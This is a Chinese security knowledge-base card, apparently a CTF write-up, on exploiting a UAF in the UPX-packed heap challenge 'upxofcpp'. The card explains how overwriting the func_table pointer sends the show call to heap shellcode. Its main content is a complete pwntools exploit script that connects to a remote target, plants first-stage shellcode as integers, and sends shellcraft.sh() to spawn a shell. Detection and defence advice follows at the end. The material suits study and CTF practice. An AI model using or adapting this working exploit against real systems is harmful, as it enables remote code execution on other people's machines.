---
id: binary-pwn-heap-upx-uaf-func-table-heap-shellcode
title: UPX 加壳保留 RWX 段 + free 未置空指针 UAF：把 node 的 func_table 指针改到堆上伪造函数表，show 槽指向堆上 shellcode
type: scenario
domain: binary
path: binary/pwn/heap
technique: upx-rwx-uaf-func-table-pointer-heap-shellcode
tags:
- pwn
- heap
- uaf
- function-table
- function-pointer
- shellcode
- rwx
- upx
- ctf
cve: []
severity: high
confidence: medium
status: verified
created: '2026-12-16'
updated: '2026-12-16'
verification:
  verified_by: V1331
  verified_at: '2026-12-16T20:05:42+08:00'
  notes: 已对照原文 PoC 与思路核对：new(0,2,2)→手工为下标1建 6 个整数(0,0,0x51515e50,0x53415f58,0x00050f5a,0xdead)→new(2,2,2)→free(1)→new(3,8,2)→free(0)→show(0)→发送 NOP sled+shellcraft.sh 与原文一致，首段整数小端字节 50 5e 51 51 58 5f 41 53 5a 0f 05 的解码正确；具体哪一节点/槽被覆写原文未说明（卡中已注明）；dedup 判 new；未设 affected_versions；未复跑。
url: /docs/binary/pwn/heap/binary-pwn-heap-upx-uaf-func-table-heap-shellcode/
draft: false
kb_aliases:
- upxofcpp
- UAF 函数表指针劫持
- func_table show 槽
- 堆上伪造函数表
- free 未清空指针 shellcode
- UPX RWX shellcode
---

## 一句话结论

一道 UPX 加壳的堆题（主程序内存段可读可写可执行）：节点 node 结构体里有一个指向函数调用表的指针 `*func_table`，`free` 节点后程序不把指针置空，攻击者可以通过后续 `new` 的整数内容覆盖悬垂节点/重占其堆块，把 `*func_table` 构造为指向堆上的伪造函数表、让伪造表的 `show` 槽指向堆上的 shellcode；之后对已释放节点调用 `show` 触发 UAF，控制流跳到堆上执行首段 shellcode（随后读入并执行二阶段 `shellcraft.sh()`）。

## 原理

- **UPX 加壳后段仍然可写可执行**：UPX 壳保留了原程序段属性（原文观察“upx加壳，主程序空间可读可写可执行”），堆/可写数据区域中的指令可以执行，所以能把 shellcode 放在堆上而不是只能找 ROP gadget。
- **UAF 来源**：`free` 只释放节点堆块/条目，不把结构体中的指针字段清空；之后对同一 index 的操作仍会按旧指针解引用。
- **node 的 `*func_table` 间接调用**：节点结构体中包含函数表指针 `*func_table`，`show` 等操作通过 `func_table->show(...)` 调用（函数指针表）。指针字段在结构中可被越界写入/重新分配的同大小数据覆盖，从而完全可控。
- **利用思路**：原文描述为“通过构造使得 `*func_table` 指到堆，使得 `*func_table` 的 show 函数指向堆上，在 show 函数指向的堆上构造 shellcode”：让悬垂节点的 `func_table` 指向精心布置的堆数据（假函数表），假表里 `show` 条目填堆上 shellcode 的地址；调用 `show(0)` 时 `call [func_table->show]` 直接跳到堆上执行。
- **首段 / 二段 shellcode**：原文把一段 `push/pop/syscall` 小 shellcode 以整数数组形式写入某个向量（`0x51515e50`、`0x53415f58`、`0x00050f5a` 等整数按小端组成 `50 5e 51 51 58 5f 41 53 5a 0f 05...`，即 push rax; pop rsi; push rcx; push rcx; pop rax; pop rdi; push r11; pop rdx; syscall），用于第一阶段的 syscall；随后发送 `'\x90'*0x90 + asm(shellcraft.sh())` 作为后续 shellcode。
- **为何要这样的组合**：堆题里直接劫持函数表比覆盖 malloc_hook/free_hook 更直接；加壳后 RWX 省去了 mprotect/ROP 步骤。

## 触发条件

- 64 位（或 32 位）堆题程序对“节点”提供 `new(index, size, ints)`、`free(index)`、`show(index)` 等菜单操作。
- 节点结构体含函数表指针（`*func_table` 或等价的函数指针数组），且 `show` 等操作会间接调用它；`free` 后指针未置空/仍可从数组访问（UAF）。
- 能通过 `new` 的可控内容（整数数组/数据内容）覆写悬垂节点的字段，或让释放出的堆块被同大小新分配复用从而写入假函数表和 shellcode。
- 进程内存（堆或主程序段）可写可执行（原文因 UPX 加壳保留 RWX；否则需先 mprotect 或走 ROP）。
- 能控制 `show` 调用时被间接跳转的函数指针值（即 `func_table->show` 槽）。

## 利用步骤

1. 逆向程序：确认 node 结构体里 `*func_table` 的位置和 `show` 间接调用点（`node->func_table->show(node)` 之类）、`new` 每次分配的大小规则、`free` 不清指针的 UAF。
2. 用 `new` 布置假函数表数据与即将执行的 shellcode：
   - 原文先 `new(0,2,2)` 建下标 0 的节点（2 个整数）；
   - 再手工菜单为下标 1 建 6 个整数：`[0, 0, 0x51515e50, 0x53415f58, 0x00050f5a, 0xdead]`（小端拼出首段 push/pop/syscall shellcode）；
   - `new(2,2,2)` 再建一个节点。
3. 制造 UAF/覆盖：`free(1)` 释放带数据的节点；`new(3,8,2)` 申请 8 个整数复用/覆盖释放出的堆区（把 `func_table` 指向堆上伪造表/把 show 槽写成 shellcode 地址）；再 `free(0)` 留下下标 0 的悬垂节点。
4. `show(0)`：程序走 `node0->func_table->show(...)` → 跳到堆上 shellcode；随后发送 `'\x90'*0x90 + asm(shellcraft.sh())` 送入二阶段 shellcode 并拿 shell。
5. 按目标实际菜单/偏移调整每次 size 与整数数量即可复现。

## PoC

```python
from pwn import *
context.update(os='linux', arch='amd64')
# p = process('./upxofcpp', env={'LD_PRELOAD': './libc-2.23.so'})
p = remote('target', 10000)

def new(idx, size, intg):
    p.sendlineafter('Your choice:', '1')
    p.sendlineafter('Index:', str(idx))
    p.sendlineafter('Size:', str(size))
    p.sendafter('Input %d integers, -1 to stop:' % size, (str(intg) + '\n') * size)

def free(idx):
    p.sendlineafter('Your choice:', '2')
    p.sendlineafter('vec index:', str(idx))

def show(idx):
    p.sendlineafter('Your choice:', '4')
    p.sendlineafter('index:', str(idx))

# 首段 shellcode 以 6 个整数写入 vec 1：小端字节 = 50 5e 51 51 58 5f 41 53 5a 0f 05 ...
new(0, 2, 2)
p.sendlineafter('Your choice:', '1')
p.sendlineafter('Index:', '1')
p.sendlineafter('Size:', '6')
sc_ints = '0\n' * 2 \
        + str(0x51515e50) + '\n' + str(0x53415f58) + '\n' \
        + str(0x00050f5a) + '\n' + str(0xdead) + '\n'
p.sendafter('Input 6 integers, -1 to stop:', sc_ints)
new(2, 2, 2)
free(1)
new(3, 8, 2)
free(0)

show(0)                                     # UAF：func_table->show -> 堆上 shellcode
p.send(b'\x90' * 0x90 + asm(shellcraft.sh()))  # 二阶段 shellcode
p.interactive()
```

注：PoC 按原文脚本整理；`0x51515e50` 等整数为原文构造的首段 shellcode 字，具体覆盖关系（哪个节点/槽被改写）随程序实现；未在本机复跑。

## 变体与关联

- 变体（同型 UAF 函数指针覆写）：[[binary-pwn-heap-uaf-function-pointer-hijack]]（free 后不置空，复用同大小块改对象起始处的函数指针）、[[binary-pwn-heap-hacknote-content-overlaps-struct-funcptr]]、[[binary-pwn-heap-adjacent-chunk-funcptr-overwrite]]、[[binary-pwn-heap-pack-stale-cap-oob-note-struct-function-pointer]]。
- 变体：函数表指针被改到堆上后，`show` 槽可填 `system`/one_gadget/栈迁移 gadget 而不是 shellcode；无 RWX 时先在堆上放 ROP 再 `setcontext` 迁移。
- 边界：程序若 `free` 后清空指针/使用引用计数，或函数表在只读段且每次调用重新校验，则 UAF 不可控制；堆不可执行时需改用 ROP/`mprotect`；UPX 解壳后若段权限恢复为 RX 则堆上 shellcode 不可执行。

## 检测与防御

- 检测：代码审计堆菜单题的 `free` 是否置空指针；结构体内的函数表指针是否为常量（放只读段）且调用前校验；二进制用 `checksec`/`readelf -l` 检查 RWX 段与 UPX 壳；运行期检测堆上执行（W^X 强制/proc maps 中堆可执行）。
- 防御：`free` 后立即将数组/全局指针置 NULL 并校验 index 有效性；把函数表放只读段、用枚举常量索引函数数组而不是从对象里读函数指针；编译/加载时启用 NX/W^X（`-z noexecstack`、`PT_GNU_STACK` 不含 X、禁用可执行堆）、Full RELRO、canary、ASLR；拆掉不必要的 UPX 壳或解壳后恢复权限。
